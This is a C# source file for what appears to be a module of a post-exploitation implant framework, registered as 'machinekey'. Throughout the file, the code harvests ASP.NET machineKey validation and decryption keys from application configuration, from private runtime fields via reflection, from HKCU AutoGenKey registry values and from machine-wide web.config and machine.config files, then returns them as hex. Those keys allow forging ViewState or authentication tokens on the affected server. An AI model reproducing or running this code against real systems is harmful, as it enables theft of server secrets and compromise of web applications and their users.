using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class MachineKeyModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "machinekey";
            o["typeName"] = "MachineKeyModule";
            o["methods"] = new string[] { "info", "list", "run" };
            o["description"] = "Read ASP.NET machineKey validation/decryption keys and autogen keys";
            return o;
        }

        public object list(IDictionary<string, object> args) { return Execute(); }
        public object run(IDictionary<string, object> args) { return Execute(); }

        private static void AddSection(List<object> sections, StringBuilder raw, string source, string path, string validation, string validationKey, string decryption, string decryptionKey)
        {
            Dictionary<string, object> s = new Dictionary<string, object>();
            s["source"] = source;
            if (path != null && path.Length > 0) s["path"] = path;
            s["validation"] = validation == null ? "" : validation;
            s["validationKey"] = validationKey == null ? "" : validationKey;
            s["decryption"] = decryption == null ? "" : decryption;
            s["decryptionKey"] = decryptionKey == null ? "" : decryptionKey;
            sections.Add(s);
            raw.AppendLine("[" + source + "]" + (path != null && path.Length > 0 ? " " + path : ""));
            raw.AppendLine("  validation   : " + s["validation"]);
            raw.AppendLine("  validationKey: " + s["validationKey"]);
            raw.AppendLine("  decryption   : " + s["decryption"]);
            raw.AppendLine("  decryptionKey: " + s["decryptionKey"]);
        }

        private static object Execute()
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<object> sections = new List<object>();
            StringBuilder raw = new StringBuilder();
            raw.AppendLine("ASP.NET: " + Environment.Version + "  x64=" + (IntPtr.Size == 8));
            try
            {
                Assembly web = typeof(HttpRuntime).Assembly;
                Type mks = web.GetType("System.Web.Configuration.MachineKeySection");
                if (mks != null)
                {
                    object sec = null;
                    try
                    {
                        MethodInfo gac = mks.GetMethod("GetApplicationConfig", BindingFlags.Static | BindingFlags.NonPublic | BindingFlags.Public);
                        if (gac != null) sec = gac.Invoke(null, null);
                    }
                    catch (Exception ex) { raw.AppendLine("[!] MachineKeySection.GetApplicationConfig: " + PostEx3Util.RootMessage(ex)); }
                    if (sec == null)
                    {
                        try
                        {
                            Type wcm = web.GetType("System.Web.Configuration.WebConfigurationManager");
                            if (wcm != null)
                            {
                                MethodInfo gs = wcm.GetMethod("GetSection", BindingFlags.Static | BindingFlags.Public, null, new Type[] { typeof(string) }, null);
                                if (gs != null) sec = gs.Invoke(null, new object[] { "system.web/machineKey" });
                            }
                        }
                        catch (Exception ex) { raw.AppendLine("[!] WebConfigurationManager.GetSection: " + PostEx3Util.RootMessage(ex)); }
                    }
                    if (sec != null)
                    {
                        string v = Prop(sec, "Validation");
                        string vk = Prop(sec, "ValidationKey");
                        string d = Prop(sec, "Decryption");
                        string dk = Prop(sec, "DecryptionKey");
                        AddSection(sections, raw, "application config", "", v, vk, d, dk);
                    }
                    else
                    {
                        raw.AppendLine("[*] MachineKeySection unavailable (not hosted in ASP.NET or key auto-generated)");
                    }
                }
            }
            catch (Exception ex)
            {
                raw.AppendLine("[!] MachineKeySection: " + PostEx3Util.RootMessage(ex));
            }
            try
            {
                RegistryKey k = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\ASP.NET\\4.0.30319.0");
                if (k != null)
                {
                    object val = k.GetValue("AutoGenKeyV4");
                    k.Close();
                    byte[] b = val as byte[];
                    if (b != null)
                    {
                        string hex = PostEx3Util.Hex(b);
                        raw.AppendLine("HKCU\\Software\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeyV4: " + hex);
                        Dictionary<string, object> s = new Dictionary<string, object>();
                        s["source"] = "registry";
                        s["path"] = "HKCU\\Software\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeyV4";
                        s["autoGenKey"] = hex;
                        sections.Add(s);
                    }
                }
                RegistryKey k2 = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\ASP.NET\\2.0.50727.0");
                if (k2 != null)
                {
                    object val2 = k2.GetValue("AutoGenKey");
                    k2.Close();
                    byte[] b2 = val2 as byte[];
                    if (b2 != null)
                    {
                        string hex2 = PostEx3Util.Hex(b2);
                        raw.AppendLine("HKCU\\Software\\Microsoft\\ASP.NET\\2.0.50727.0\\AutoGenKey: " + hex2);
                        Dictionary<string, object> s2 = new Dictionary<string, object>();
                        s2["source"] = "registry";
                        s2["path"] = "HKCU\\Software\\Microsoft\\ASP.NET\\2.0.50727.0\\AutoGenKey";
                        s2["autoGenKey"] = hex2;
                        sections.Add(s2);
                    }
                }
            }
            catch (Exception ex)
            {
                raw.AppendLine("[!] AutoGenKey registry: " + PostEx3Util.RootMessage(ex));
            }
            try
            {
                FieldInfo f = typeof(HttpRuntime).GetField("s_autogenKeys", BindingFlags.Static | BindingFlags.NonPublic);
                if (f != null)
                {
                    byte[] ak = f.GetValue(null) as byte[];
                    if (ak != null)
                    {
                        raw.AppendLine("HttpRuntime.s_autogenKeys: " + PostEx3Util.Hex(ak));
                        Dictionary<string, object> s3 = new Dictionary<string, object>();
                        s3["source"] = "HttpRuntime.s_autogenKeys";
                        s3["autoGenKey"] = PostEx3Util.Hex(ak);
                        s3["length"] = ak.Length;
                        sections.Add(s3);
                    }
                }
            }
            catch (Exception ex)
            {
                raw.AppendLine("[!] s_autogenKeys: " + PostEx3Util.RootMessage(ex));
            }
            try
            {
                string appPath = "";
                try { appPath = HttpRuntime.AppDomainAppPath; } catch (Exception) { }
                List<string> paths = new List<string>();
                string baseDir = AppDomain.CurrentDomain.BaseDirectory;
                AddPath(paths, AppDomain.CurrentDomain.SetupInformation.ConfigurationFile);
                AddPath(paths, Path.Combine(baseDir ?? "", "web.config"));
                if (!string.IsNullOrEmpty(appPath)) AddPath(paths, Path.Combine(appPath, "web.config"));
                string win = Environment.GetEnvironmentVariable("WINDIR");
                if (string.IsNullOrEmpty(win)) win = "C:\\Windows";
                string[] fx = new string[] { "Framework", "Framework64" };
                string[] ver = new string[] { "v4.0.30319", "v2.0.50727" };
                for (int i = 0; i < fx.Length; i++)
                {
                    for (int j = 0; j < ver.Length; j++)
                    {
                        string cfg = Path.Combine(Path.Combine(Path.Combine(win, "Microsoft.NET"), fx[i]), ver[j]);
                        AddPath(paths, Path.Combine(Path.Combine(cfg, "Config"), "web.config"));
                        AddPath(paths, Path.Combine(Path.Combine(cfg, "Config"), "machine.config"));
                    }
                }
                for (int i = 0; i < paths.Count; i++)
                {
                    ParseMachineKeyFile(paths[i], sections, raw);
                }
            }
            catch (Exception ex)
            {
                raw.AppendLine("[!] config scan: " + PostEx3Util.RootMessage(ex));
            }
            o["success"] = true;
            o["module"] = "machinekey";
            o["sections"] = sections;
            o["output"] = raw.ToString();
            o["raw"] = raw.ToString();
            return o;
        }

        private static void AddPath(List<string> paths, string p)
        {
            if (string.IsNullOrEmpty(p)) return;
            try
            {
                string full = Path.GetFullPath(p);
                if (!File.Exists(full)) return;
                for (int i = 0; i < paths.Count; i++)
                {
                    if (string.Equals(paths[i], full, StringComparison.OrdinalIgnoreCase)) return;
                }
                paths.Add(full);
            }
            catch (Exception) { }
        }

        private static void ParseMachineKeyFile(string path, List<object> sections, StringBuilder raw)
        {
            try
            {
                XmlDocument doc = new XmlDocument();
                doc.XmlResolver = null;
                doc.Load(path);
                XmlNodeList nodes = doc.SelectNodes("//machineKey");
                if (nodes == null || nodes.Count == 0) return;
                for (int i = 0; i < nodes.Count; i++)
                {
                    XmlNode n = nodes[i];
                    if (n.Attributes == null) continue;
                    string vk = Attr(n, "validationKey");
                    string dk = Attr(n, "decryptionKey");
                    string v = Attr(n, "validation");
                    string d = Attr(n, "decryption");
                    AddSection(sections, raw, "config file", path, v, vk, d, dk);
                }
            }
            catch (Exception) { }
        }

        private static string Attr(XmlNode n, string name)
        {
            XmlAttribute a = n.Attributes[name];
            return a == null ? "" : a.Value;
        }

        private static string Prop(object obj, string name)
        {
            try
            {
                PropertyInfo p = obj.GetType().GetProperty(name, BindingFlags.Public | BindingFlags.Instance | BindingFlags.IgnoreCase);
                if (p == null) return "";
                object v = p.GetValue(obj, null);
                return v == null ? "" : v.ToString();
            }
            catch (Exception)
            {
                return "";
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("machinekey", new MachineKeyModule());
        }
    }
}
